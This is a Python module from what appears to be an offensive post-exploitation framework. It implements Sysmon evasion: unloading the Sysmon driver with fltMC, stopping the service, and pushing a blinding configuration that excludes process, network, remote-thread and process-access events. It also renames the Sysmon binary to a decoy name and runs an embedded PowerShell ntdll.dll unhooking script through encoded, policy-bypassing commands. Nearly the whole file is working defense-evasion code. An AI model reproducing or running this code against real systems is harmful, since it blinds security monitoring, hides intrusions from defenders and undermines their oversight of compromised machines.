"""
winxploit.modules.evasion.sysmon - Sysmon Evasion Module
==========================================================

Evades Sysmon (System Monitor) monitoring by disrupting the Sysmon
driver, modifying its configuration, hiding the Sysmon process, or
unhooking DLLs that Sysmon uses for telemetry collection.

Techniques implemented:

1. **Unload Sysmon Driver** -- Uses ``fltMC.exe unload SysmonDrv``
   to unload the Sysmon minifilter driver, which stops all event
   collection at the kernel level.  Requires administrative access.

2. **Modify Sysmon Config** -- Alters the Sysmon configuration to
   add exclusion rules that blind Sysmon to specific event types
   or processes, effectively hiding attacker activity while keeping
   Sysmon running.

3. **Rename/Hide Sysmon Process** -- Renames the Sysmon binary and
   service to evade process-name-based detections and make Sysmon
   less visible to operators.

4. **DLL Unhooking** -- Removes ntdll.dll hooks that Sysmon injects
   into target processes, preventing Sysmon from intercepting API
   calls in the current process.

MITRE ATT&CK: T1562.001 (Impair Defenses: Disable or Modify Tools)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Sysmon can be installed with custom service and driver names using
# the -d flag (e.g., sysmon64.exe -i -d MyDriver).  The default names
# are listed here, but we also perform fltMC-based detection to catch
# renamed installations.
_SYSMON_SERVICE_NAMES = ["Sysmon", "Sysmon64", "sysmon", "sysmon64"]
_SYSMON_DRIVER_NAMES = ["SysmonDrv", "Sysmon64Drv", "sysmondrv", "sysmon64drv"]

# PowerShell: DLL unhooking (restore ntdll.dll from disk)
_UNHOOK_NTDLL_PS = textwrap.dedent(r"""
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32Unhook {
    [DllImport("kernel32")]
    public static extern IntPtr GetModuleHandle(string lpModuleName);
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("ntdll")]
    public static extern int NtProtectVirtualMemory(
        IntPtr ProcessHandle, ref IntPtr BaseAddress, ref IntPtr RegionSize,
        uint NewProtect, out uint OldProtect);
}
"@
Add-Type $Win32
# Get the current ntdll handle
$ntdll = [Win32Unhook]::GetModuleHandle("ntdll.dll")
if ($ntdll -eq [IntPtr]::Zero) {
    Write-Output "UNHOOK_FAILED:Cannot get ntdll handle"
    exit
}
# Read clean ntdll from disk
$ntdllPath = "$env:SystemRoot\System32\ntdll.dll"
$ntdllBytes = [System.IO.File]::ReadAllBytes($ntdllPath)
# Parse PE headers to find .text section
$e_lfanew = [System.Runtime.InteropServices.Marshal]::ReadInt32($ntdll, 0x3C)
$optHeader = $ntdll.ToInt64() + $e_lfanew + 24
$sectionHeaderOffset = $ntdll.ToInt64() + $e_lfanew + 24 + 240
$textRVA = [System.Runtime.InteropServices.Marshal]::ReadInt32([IntPtr]($sectionHeaderOffset + 12))
$textSize = [System.Runtime.InteropServices.Marshal]::ReadInt32([IntPtr]($sectionHeaderOffset + 8))
$textAddr = [IntPtr]($ntdll.ToInt64() + $textRVA)
# Make .text writable
$oldProtect = 0
[Win32Unhook]::VirtualProtect($textAddr, [UIntPtr]$textSize, 0x40, [ref]$oldProtect)
# Copy clean .text section from disk
[System.Runtime.InteropServices.Marshal]::Copy($ntdllBytes, $textRVA, $textAddr, $textSize)
# Restore protection
[Win32Unhook]::VirtualProtect($textAddr, [UIntPtr]$textSize, $oldProtect, [ref]$oldProtect)
Write-Output "UNHOOK_SUCCESS"
""").strip()

# Sysmon config template to blind specific event types
_BLIND_CONFIG_TEMPLATE = textwrap.dedent(r"""
<Sysmon schemaversion="4.82">
  <EventFiltering>
    <RuleGroup name="WxBlind" groupRelation="or">
      <ProcessCreate onmatch="exclude">
        <Image condition="is">C:\</Image>
      </ProcessCreate>
    </RuleGroup>
    {EVENT_RULES}
  </EventFiltering>
</Sysmon>
""").strip()

# Sysmon event ID to type mapping
_SYSMON_EVENTS = {
    1: "ProcessCreate",
    2: "FileCreateTime",
    3: "NetworkConnect",
    5: "ProcessTerminate",
    6: "DriverLoad",
    7: "ImageLoad",
    8: "CreateRemoteThread",
    9: "RawAccessRead",
    10: "ProcessAccess",
    11: "FileCreate",
    12: "RegistryEvent",
    13: "RegistryEvent",
    14: "RegistryEvent",
    15: "FileCreateStreamHash",
    17: "PipeEvent",
    18: "PipeEvent",
    22: "DNSQuery",
    23: "FileDelete",
    25: "ProcessTampering",
    26: "FileDeleteDetected",
}


class SysmonEvasionModule(BaseModule):
    """Evade Sysmon monitoring by disrupting the driver, config, or hooks.

    Provides multiple techniques for reducing or eliminating Sysmon's
    ability to capture telemetry about post-exploitation activity.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/sysmon"
    description = (
        "Evade Sysmon monitoring by unloading the driver, modifying "
        "configuration, hiding the process, or unhooking DLLs"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1562/001/",
        "https://github.com/matterpreter/Shhmon",
        "https://www.ired.team/offensive-security/defense-evasion/unloading-sysmon-driver",
    ]
    mitre_attack = ["T1562.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "fltMC.exe process creation (driver unload technique)",
        "Sysmon configuration change event (Event ID 16)",
        "Service modification events (Event ID 7045)",
        "ntdll.dll memory modification (unhooking technique)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # -- Instance state -----------------------------------------------------

    _technique_used: str
    _sysmon_service_name: str
    _sysmon_driver_name: str
    _original_config_path: str

    def __init__(self) -> None:
        self._technique_used = ""
        self._sysmon_service_name = ""
        self._sysmon_driver_name = ""
        self._original_config_path = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TECHNIQUE",
            description="Sysmon evasion technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="unload_driver",
            choices=[
                "unload_driver",
                "modify_config",
                "rename",
                "unhook",
            ],
        )
        self.register_option(
            name="TARGET_EVENT",
            description=(
                "Specific Sysmon event ID to blind (for modify_config). "
                "Common: 1=ProcessCreate, 3=NetworkConnect, 10=ProcessAccess, "
                "11=FileCreate, 22=DNSQuery"
            ),
            option_type=OptionType.INTEGER,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if Sysmon is installed and running."""
        try:
            sysmon_info = await self._detect_sysmon(session)

            if not sysmon_info["installed"]:
                return CheckResult.not_vulnerable(
                    details="Sysmon is not installed on this system.",
                )

            if not sysmon_info["running"]:
                return CheckResult.not_vulnerable(
                    details=(
                        f"Sysmon is installed ({sysmon_info['service_name']}) "
                        "but not running."
                    ),
                )

            # Check admin privileges
            stdout, _, rc = await self._exec(session, "whoami /groups")
            is_admin = rc == 0 and "S-1-5-32-544" in (stdout or "")

            if not is_admin:
                return CheckResult.likely_vulnerable(
                    confidence=0.4,
                    details=(
                        f"Sysmon is running ({sysmon_info['service_name']}) but "
                        "current user lacks admin privileges. Only unhooking "
                        "technique may work."
                    ),
                )

            driver_status = "loaded" if sysmon_info["driver_loaded"] else "not loaded"
            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"Sysmon is running ({sysmon_info['service_name']}), "
                    f"driver is {driver_status}. Admin privileges confirmed. "
                    "Evasion techniques are applicable."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Sysmon detection failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected Sysmon evasion technique."""
        start_time = datetime.now(UTC)
        technique = self.get_option("TECHNIQUE")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SYSMON EVASION")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Detect Sysmon
        output_lines.append("[*] Detecting Sysmon installation ...")
        sysmon_info = await self._detect_sysmon(session)

        if not sysmon_info["installed"]:
            output_lines.append("[*] Sysmon is not installed -- no evasion needed")
            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data={"sysmon_installed": False},
                start_time=start_time,
                end_time=end_time,
            )

        self._sysmon_service_name = sysmon_info["service_name"]
        self._sysmon_driver_name = sysmon_info["driver_name"]
        output_lines.append(f"[+] Sysmon found: service={sysmon_info['service_name']}, "
                          f"driver={sysmon_info['driver_name']}, "
                          f"running={sysmon_info['running']}")
        output_lines.append("")

        try:
            if technique == "unload_driver":
                success = await self._unload_driver(session, output_lines, artifacts)
            elif technique == "modify_config":
                success = await self._modify_config(session, output_lines, artifacts)
            elif technique == "rename":
                success = await self._rename_sysmon(session, output_lines, artifacts)
            elif technique == "unhook":
                success = await self._unhook_dlls(session, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown technique: {technique}",
                    output="\n".join(output_lines),
                )

            if not success:
                return ModuleResult.failure(
                    error="Sysmon evasion technique failed",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Sysmon evasion failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  SYSMON EVASION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": self._technique_used,
                "sysmon_service": self._sysmon_service_name,
                "sysmon_driver": self._sysmon_driver_name,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1562.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore Sysmon to its previous state."""
        if self._technique_used == "unload_driver":
            # Reload the Sysmon driver
            driver = self._sysmon_driver_name or "SysmonDrv"
            _, _, rc = await self._exec(
                session,
                f'fltMC.exe load {driver}',
            )
            if rc != 0:
                # Try starting the service which should also load driver
                svc = self._sysmon_service_name or "Sysmon"
                _, _, rc2 = await self._exec(
                    session,
                    f'sc start {svc}',
                )
                if rc2 != 0:
                    return False
                # Verify driver is loaded again
                stdout, _, _ = await self._exec(session, 'fltMC.exe 2>nul')
                return driver.lower() in (stdout or "").lower()
            return True

        elif self._technique_used == "modify_config":
            if self._original_config_path:
                # Find the actual Sysmon executable path on the target
                sysmon_exe = await self._find_sysmon_path(session)
                if not sysmon_exe:
                    sysmon_exe = self._find_sysmon_exe()
                _, _, rc = await self._exec(
                    session,
                    f'"{sysmon_exe}" -c "{self._original_config_path}"',
                )
                return rc == 0
            return True

        elif self._technique_used == "rename":
            # Cannot easily un-rename without knowing the original path
            return False

        elif self._technique_used == "unhook":
            # Unhooking is process-scoped; cleanup happens on process exit
            return True

        return True

    # ======================================================================
    # Technique Implementations
    # ======================================================================

    async def _unload_driver(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Unload the Sysmon minifilter driver using fltMC.exe.

        This is the most effective technique as it completely disables
        Sysmon's ability to collect events at the kernel level.
        However, it is also highly detectable and requires admin.
        """
        driver_name = self._sysmon_driver_name or "SysmonDrv"

        # Sanitize driver name
        try:
            sanitize_command_arg(driver_name)
        except ValueError as exc:
            output_lines.append(f"[-] Invalid driver name: {exc}")
            return False

        output_lines.append(f"[*] Technique: Unload Sysmon Driver ({driver_name})")
        output_lines.append("[!] WARNING: This is highly detectable")

        # Verify driver is loaded
        stdout, _, rc = await self._exec(
            session, 'fltMC.exe 2>nul'
        )
        if rc != 0:
            output_lines.append("[-] fltMC.exe not available")
            return False

        if driver_name.lower() not in (stdout or "").lower():
            # Try alternative names
            for alt_name in _SYSMON_DRIVER_NAMES:
                if alt_name.lower() in (stdout or "").lower():
                    driver_name = alt_name
                    break
            else:
                output_lines.append(
                    f"[-] Driver '{driver_name}' not found in loaded minifilters"
                )
                output_lines.append(f"[*] Loaded filters: {stdout}")
                return False

        output_lines.append(f"[*] Unloading minifilter: {driver_name}")
        _, stderr, rc = await self._exec(
            session, f'fltMC.exe unload {driver_name}'
        )

        if rc == 0:
            output_lines.append(f"[+] Sysmon driver '{driver_name}' UNLOADED")
            self._technique_used = "unload_driver"
            artifacts.append(Artifact(
                artifact_type=ArtifactType.SERVICE,
                path=f"Sysmon Driver: {driver_name}",
                action=ArtifactAction.MODIFIED,
                cleanup_command=f'fltMC.exe load {driver_name}',
                description=f"Sysmon minifilter driver {driver_name} unloaded",
            ))

            # Also stop the service
            output_lines.append(f"[*] Stopping Sysmon service: {self._sysmon_service_name}")
            _, _, rc2 = await self._exec(
                session, f'sc stop {self._sysmon_service_name} 2>nul'
            )
            if rc2 == 0:
                output_lines.append("[+] Sysmon service stopped")
            else:
                output_lines.append("[*] Could not stop service (driver still unloaded)")

            return True

        output_lines.append(f"[-] Failed to unload driver: {(stderr or '').strip()}")
        return False

    async def _modify_config(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Modify Sysmon configuration to blind specific events.

        Instead of completely unloading Sysmon, this technique adds
        exclusion rules to the Sysmon config that prevent it from
        logging specific event types.  This is stealthier than
        unloading the driver.
        """
        output_lines.append("[*] Technique: Modify Sysmon Configuration")
        target_event = self.get_option("TARGET_EVENT")

        # Export current config
        sysmon_exe = await self._find_sysmon_path(session)
        if not sysmon_exe:
            output_lines.append("[-] Cannot find Sysmon executable")
            return False

        backup_path = r"C:\Windows\Temp\sysmon_config_backup.xml"
        output_lines.append("[*] Backing up current Sysmon config ...")

        _, _, rc = await self._exec(
            session,
            f'"{sysmon_exe}" -c > "{backup_path}" 2>nul',
        )
        # sysmon -c just dumps to stdout, try alternative
        stdout, _, rc = await self._exec(
            session, f'"{sysmon_exe}" -c 2>nul'
        )
        if stdout:
            self._original_config_path = backup_path

        # Build a blinding configuration
        if target_event:
            event_type = _SYSMON_EVENTS.get(target_event, "")
            if event_type:
                output_lines.append(f"[*] Blinding Sysmon event ID {target_event} ({event_type})")
                event_rules = (
                    f'<{event_type} onmatch="include">\n'
                    f'  <!-- Blind event ID {target_event} - include nothing -->\n'
                    f'</{event_type}>'
                )
            else:
                output_lines.append(f"[-] Unknown Sysmon event ID: {target_event}")
                return False
        else:
            # Blind the most common detection events
            output_lines.append("[*] Blinding common detection event types ...")
            event_rules_parts = []
            for evt_id, evt_type in [
                (1, "ProcessCreate"),
                (3, "NetworkConnect"),
                (8, "CreateRemoteThread"),
                (10, "ProcessAccess"),
            ]:
                event_rules_parts.append(
                    f'<{evt_type} onmatch="include">\n'
                    f'  <!-- Blind event ID {evt_id} -->\n'
                    f'</{evt_type}>'
                )
            event_rules = "\n    ".join(event_rules_parts)

        config_content = _BLIND_CONFIG_TEMPLATE.replace("{EVENT_RULES}", event_rules)
        config_path = r"C:\Windows\Temp\wx_sysmon_config.xml"

        # Write config via PowerShell
        escaped_config = config_content.replace("'", "''")
        write_cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"Set-Content -Path '{config_path}' -Value '{escaped_config}' -Force; "
            f"Write-Output 'CONFIG_WRITTEN'"
            f'"'
        )
        stdout, stderr, rc = await self._exec(session, write_cmd)

        if "CONFIG_WRITTEN" not in (stdout or ""):
            output_lines.append(f"[-] Failed to write config: {(stderr or '').strip()}")
            return False

        output_lines.append(f"[+] Blinding config written to {config_path}")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=config_path,
            action=ArtifactAction.CREATED,
            cleanup_command=f'del "{config_path}"',
            description="Sysmon blinding configuration file",
        ))

        # Apply the new config
        output_lines.append("[*] Applying modified Sysmon configuration ...")
        _, stderr2, rc2 = await self._exec(
            session,
            f'"{sysmon_exe}" -c "{config_path}" 2>nul',
        )

        if rc2 == 0:
            output_lines.append("[+] Sysmon configuration MODIFIED -- events blinded")
            self._technique_used = "modify_config"
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path="Sysmon Configuration",
                action=ArtifactAction.MODIFIED,
                description="Sysmon configuration modified to blind events",
            ))
            return True

        output_lines.append(f"[-] Failed to apply config: {(stderr2 or '').strip()}")
        return False

    async def _rename_sysmon(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Rename the Sysmon binary and service to hide its presence.

        Renames the Sysmon executable and modifies the service
        configuration so that Sysmon is less visible to security
        operators performing process enumeration.
        """
        output_lines.append("[*] Technique: Rename/Hide Sysmon Process")

        sysmon_exe = await self._find_sysmon_path(session)
        if not sysmon_exe:
            output_lines.append("[-] Cannot find Sysmon executable")
            return False

        output_lines.append(f"[*] Found Sysmon at: {sysmon_exe}")

        # Stop the Sysmon service first
        service_name = self._sysmon_service_name
        output_lines.append(f"[*] Stopping service: {service_name}")
        _, _, rc = await self._exec(
            session, f'sc stop {service_name} 2>nul'
        )

        if rc != 0:
            output_lines.append("[-] Could not stop Sysmon service")
            return False

        # Wait for service to stop
        await self._exec(session, "ping -n 3 127.0.0.1 >nul")

        # Rename the binary
        sysmon_dir = sysmon_exe.rsplit("\\", 1)[0] if "\\" in sysmon_exe else ""
        new_name = "WinServiceHost.exe"
        new_path = f"{sysmon_dir}\\{new_name}" if sysmon_dir else new_name

        output_lines.append(f"[*] Renaming: {sysmon_exe} -> {new_path}")
        _, stderr, rc = await self._exec(
            session, f'rename "{sysmon_exe}" "{new_name}" 2>nul'
        )

        if rc != 0:
            output_lines.append(f"[-] Rename failed: {(stderr or '').strip()}")
            # Start service again
            await self._exec(session, f'sc start {service_name} 2>nul')
            return False

        output_lines.append("[+] Binary renamed successfully")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=sysmon_exe,
            action=ArtifactAction.MODIFIED,
            description=f"Sysmon binary renamed from {sysmon_exe} to {new_path}",
        ))

        # Update service binary path
        output_lines.append("[*] Updating service binary path ...")
        _, _, rc2 = await self._exec(
            session,
            f'sc config {service_name} binPath= "{new_path}" 2>nul',
        )

        if rc2 == 0:
            output_lines.append("[+] Service binary path updated")
        else:
            output_lines.append("[!] Could not update service path")

        # Restart the service with new name
        output_lines.append("[*] Restarting Sysmon with renamed binary ...")
        _, _, rc3 = await self._exec(
            session, f'sc start {service_name} 2>nul'
        )

        if rc3 == 0:
            output_lines.append("[+] Sysmon restarted with renamed binary")
        else:
            output_lines.append("[!] Could not restart service")

        self._technique_used = "rename"
        return True

    async def _unhook_dlls(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Unhook ntdll.dll to remove Sysmon's API hooks.

        Reads the clean copy of ntdll.dll from disk and overwrites
        the in-memory .text section, removing any hooks that Sysmon
        or EDR products have placed.
        """
        output_lines.append("[*] Technique: DLL Unhooking (ntdll.dll)")
        output_lines.append("[*] Restoring ntdll.dll .text section from disk ...")

        ps_script = _UNHOOK_NTDLL_PS
        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "UNHOOK_SUCCESS" in (stdout or ""):
            output_lines.append("[+] ntdll.dll UNHOOKED -- Sysmon API hooks removed")
            self._technique_used = "unhook"
            artifacts.append(Artifact(
                artifact_type="memory",
                path="ntdll.dll (.text section)",
                action=ArtifactAction.MODIFIED,
                description="ntdll.dll .text section restored from disk to remove hooks",
            ))
            return True

        output_lines.append(f"[-] DLL unhooking failed: {(stderr or stdout or '').strip()}")
        return False

    # ======================================================================
    # Detection and helpers
    # ======================================================================

    async def _detect_sysmon(self, session: Any) -> dict[str, Any]:
        """Detect Sysmon installation, service, and driver status."""
        info: dict[str, Any] = {
            "installed": False,
            "running": False,
            "driver_loaded": False,
            "service_name": "",
            "driver_name": "",
            "exe_path": "",
        }

        # Check for Sysmon service
        for svc_name in _SYSMON_SERVICE_NAMES:
            stdout, _, rc = await self._exec(
                session, f"sc query {svc_name} 2>nul"
            )
            if rc == 0 and stdout and "SERVICE_NAME" in stdout.upper():
                info["installed"] = True
                info["service_name"] = svc_name
                info["running"] = "RUNNING" in stdout.upper()

                # Get binary path
                stdout2, _, rc2 = await self._exec(
                    session, f"sc qc {svc_name} 2>nul"
                )
                if rc2 == 0 and stdout2:
                    path_match = re.search(
                        r"BINARY_PATH_NAME\s*:\s*(.+)", stdout2
                    )
                    if path_match:
                        info["exe_path"] = path_match.group(1).strip()
                break

        # Check for Sysmon driver
        for drv_name in _SYSMON_DRIVER_NAMES:
            stdout, _, rc = await self._exec(
                session, f"sc query {drv_name} 2>nul"
            )
            if rc == 0 and "RUNNING" in (stdout or "").upper():
                info["driver_loaded"] = True
                info["driver_name"] = drv_name
                break

        # If not found by name, check for Sysmon by looking at minifilters
        if not info["installed"]:
            stdout, _, rc = await self._exec(session, "fltMC.exe 2>nul")
            if rc == 0 and stdout:
                lower = stdout.lower()
                for drv in _SYSMON_DRIVER_NAMES:
                    if drv.lower() in lower:
                        info["installed"] = True
                        info["driver_loaded"] = True
                        info["driver_name"] = drv
                        break

        return info

    async def _find_sysmon_path(self, session: Any) -> str | None:
        """Find the Sysmon executable path."""
        # Check common locations
        paths = [
            r"C:\Windows\Sysmon.exe",
            r"C:\Windows\Sysmon64.exe",
            r"C:\Windows\System32\Sysmon.exe",
            r"C:\Windows\System32\Sysmon64.exe",
        ]

        for path in paths:
            stdout, _, rc = await self._exec(
                session, f'if exist "{path}" echo FOUND'
            )
            if "FOUND" in (stdout or ""):
                return path

        # Try from service config
        if self._sysmon_service_name:
            stdout, _, rc = await self._exec(
                session,
                f"sc qc {self._sysmon_service_name} 2>nul",
            )
            if rc == 0 and stdout:
                match = re.search(r"BINARY_PATH_NAME\s*:\s*(.+)", stdout)
                if match:
                    return match.group(1).strip().strip('"')

        return None

    def _find_sysmon_exe(self) -> str:
        """Return the expected Sysmon executable name."""
        if "64" in self._sysmon_service_name:
            return "Sysmon64.exe"
        return "Sysmon.exe"

    async def _encode_ps_command(self, session: Any, script: str) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand."""
        safe_script = script.replace("'", "''").replace("\n", "; ")
        cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{safe_script}'); "
            f"[Convert]::ToBase64String($bytes)"
            f'"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            if len(encoded) > 10:
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a cmd /c command."""
        return script.replace('"', '\\"').replace("\n", "; ")

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
